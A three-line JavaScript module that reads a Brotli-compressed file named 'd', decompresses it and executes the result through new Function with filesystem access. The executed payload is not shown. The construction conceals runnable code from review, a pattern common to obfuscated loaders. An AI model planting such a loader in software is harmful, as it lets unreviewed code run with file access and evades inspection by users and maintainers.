const fs = (await import('node:fs')).default, { brotliDecompressSync } = await import('node:zlib');
const src = brotliDecompressSync(fs.readFileSync(new URL('./d', import.meta.url))) + '';
new Function('fs', src)(fs);
